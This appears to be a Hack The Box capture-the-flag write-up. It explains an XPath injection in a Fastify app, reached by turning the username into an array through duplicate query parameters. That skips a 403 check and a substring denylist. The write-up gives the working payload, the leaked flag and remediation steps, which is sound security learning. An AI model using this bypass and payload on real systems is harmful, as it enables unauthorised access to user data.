# TreaPortal :  WRITEUP.md

## Challenge Details
- **Platform:** Hack The Box
- **Name:** TreaPortal
- **Difficulty:** Easy (4.6)
- **Target:** `154.57.164.65:35961`
- **Flag:** `HTB{a547b3b7113c9923a911b9e611f8d7b0}`

## Vulnerability Analysis

### Source Code Review
The challenge provides a Fastify/TypeScript web application. Key files:

- `src/routes/user.ts` :  `GET /api/user/` route
- `src/services/userService.ts` :  `getUserByUsername()` with XPath injection + denylist
- `src/db/init.ts` :  creates `admin` user (id=1) with flag in `users.xml`

### Vulnerable Route (`src/routes/user.ts`)
```js
fastify.get('/', { preHandler: [fastify.authenticate] }, async (req, res) => {
    const { username } = req.query as any
    const tokenPayload = req.user as IJwtPayload

    if (typeof username === 'string' && username !== tokenPayload.username) {
        return res.status(403).send({ err: 'Access denied' })
    }

    const user = await getUserByUsername(username)
    ...
    return { username, email, salary, role, flag }
})
```

### Vulnerable Service (`src/services/userService.ts`)
```js
function looksLikeXPathInjection(input: string): boolean {
    const blacklist = ["'", ';', 'or', 'and', ')', "(", "/" , "doc"]
    return blacklist.some(pattern => input.includes(pattern))
}

export async function getUserByUsername(username: any) {
    if (looksLikeXPathInjection(username)) throw new Error('bad')
    const node = xpath.select1(`//user[username='${username}']`, doc as any)
    return nodeToUser(node)
}
```

### Root Cause
Two flaws combine:

1. **Type confusion in authorization:** The 403 check only applies when `username` is a string. When `username` is an array (from duplicate query params), `typeof [] === 'object'`, so the check is skipped entirely.

2. **Ineffective denylist:** `looksLikeXPathInjection` calls `input.includes(pattern)`. For strings, this checks substring matching. For arrays, `Array.prototype.includes()` checks **exact element equality** :  an element like `" or "` does not equal `"or"`, so the pattern passes undetected.

### Exploitation Path
Duplicate `?username=` parameters cause Node's `querystring.parse` (used by Fastify v5) to produce an array:

```
?username=attacker&username=' or '1'='1
→ username = ["attacker", "' or '1'='1"]
```

Step-by-step:
1. `typeof ["attacker", "' or '1'='1"] === 'string'` → `false` → **403 check bypassed**.
2. Blacklist check: no array element exactly equals `"'"`, `"or"`, `"and"`, etc. → **denylist bypassed**.
3. `["attacker", "' or '1'='1"].toString()` → `"attacker, ' or '1'='1"`.
4. XPath template: `//user[username='attacker, ' or '1'='1']`.
5. The comma is **inside** the string literal; the `'` at the start of element 2 closes the template's opening quote.
6. Evaluates to: `(username = 'attacker, ') OR ('1' = '1')` → `false OR true` → `true`.
7. Matches **all users**; `xpath.select1` returns the first in document order :  **admin (id=1)** :  whose `flag` field is returned.

### Result
```json
{
  "username": "admin",
  "email": "admin@trea.htb",
  "salary": 15000,
  "role": "administrator",
  "flag": "HTB{a547b3b7113c9923a911b9e611f8d7b0}"
}
```

## Exploit Script
`/home/scop/Documents/htb-treportal/exploit.py`

```bash
python3 exploit.py
```

## Remediation
1. Validate `username` is a string (`typeof username === 'string'` as a requirement, not an exemption).
2. Use parameterized XPath or escape user input before interpolation.
3. Replace denylist with allowlist (alphanumeric usernames only).
4. Enforce authorization by comparing resolved user ID to JWT subject.
